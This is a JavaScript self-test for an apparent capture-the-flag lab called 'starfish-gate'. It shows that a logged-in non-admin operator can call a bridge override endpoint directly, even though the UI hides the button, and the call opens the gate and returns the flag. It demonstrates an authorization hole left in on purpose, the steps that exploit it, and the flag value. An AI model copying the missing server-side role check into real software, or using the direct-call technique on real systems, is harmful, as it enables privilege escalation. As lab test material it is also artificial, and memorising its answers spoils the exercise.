// Self-check for starfish-gate (M12) — Broken Function-Level Authorization.
// Proves: an unauthenticated override is rejected; a logged-in NON-admin operator
// (role=operator) can call POST /api/bridge/override even though the UI hides it,
// which opens the gate and emits impact.proven exactly once; the admin-only hint
// in the dashboard does not actually enforce authorization server-side.
import assert from "node:assert/strict";
import { createBridgeServer } from "../app/server.js";

const FLAG = "RP{starfish-gate_k1_selftest}";
const events = [];
const srv = createBridgeServer({
  getFlag: () => FLAG,
  emitEvent: async (event, evidence) => (events.push({ event, evidence }), { ok: true, status: 200 }),
});
await new Promise((r) => srv.listen(0, "127.0.0.1", r));
const base = `http://127.0.0.1:${srv.address().port}`;
const req = (p, o = {}) => fetch(base + p, { redirect: "manual", ...o });

try {
  assert.equal((await req("/health")).status, 200);

  // Override with NO session -> rejected (authentication IS enforced).
  const noAuth = await req("/api/bridge/override", {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ open: true }),
  });
  assert.equal(noAuth.status, 401, "override must require a session");
  assert.equal(events.length, 0);

  // Log in as the ordinary operator (NOT admin).
  const login = await req("/login", {
    method: "POST",
    headers: { "content-type": "application/x-www-form-urlencoded" },
    body: "email=j.reyes%40vicebeach.gov&password=bridge2024",
  });
  assert.equal(login.status, 302);
  const cookie = login.headers.get("set-cookie").split(";")[0];

  // The dashboard hides the override button from a non-admin operator...
  const dash = await (await req("/dashboard", { headers: { cookie } })).text();
  assert.ok(/role: <code>operator<\/code>/.test(dash), "operator role shown");
  assert.ok(/id="override" disabled/.test(dash), "UI must render the override disabled for operators");
  // ...and the story artifact (Whistler's override) is on the audit trail.
  assert.ok(dash.includes("whistler_"), "audit artifact present");

  // Read-only status API: allowed for any operator (correct contrast).
  const status = await req("/api/bridge/status", { headers: { cookie } });
  assert.equal(status.status, 200);
  assert.equal((await status.json()).state, "LOCKED");

  // VULN: the operator calls the override endpoint directly -> it works (BFLA).
  const override = await req("/api/bridge/override", {
    method: "POST",
    headers: { "content-type": "application/json", cookie },
    body: JSON.stringify({ open: true }),
  });
  assert.equal(override.status, 200, "BFLA: non-admin override must succeed");
  const body = await override.json();
  assert.equal(body.state, "OVERRIDE-OPEN");
  assert.equal(body.override_key, FLAG, "override returns the flag");

  // Impact emitted exactly once, carrying the privilege gap.
  assert.equal(events.length, 1);
  assert.equal(events[0].event, "impact.proven");
  assert.equal(events[0].evidence.role, "operator");
  assert.equal(events[0].evidence.authorized_role, "admin");

  // Gate state really changed.
  const after = await (await req("/api/bridge/status", { headers: { cookie } })).json();
  assert.equal(after.state, "OVERRIDE-OPEN");

  // Idempotent: a second override does not emit a duplicate impact.
  await req("/api/bridge/override", { method: "POST", headers: { "content-type": "application/json", cookie }, body: "{}" });
  assert.equal(events.length, 1, "impact emitted only once");

  console.log("[starfish-gate] self-test OK — BFLA override works for a non-admin operator; impact emitted once.");
} finally {
  srv.close();
}
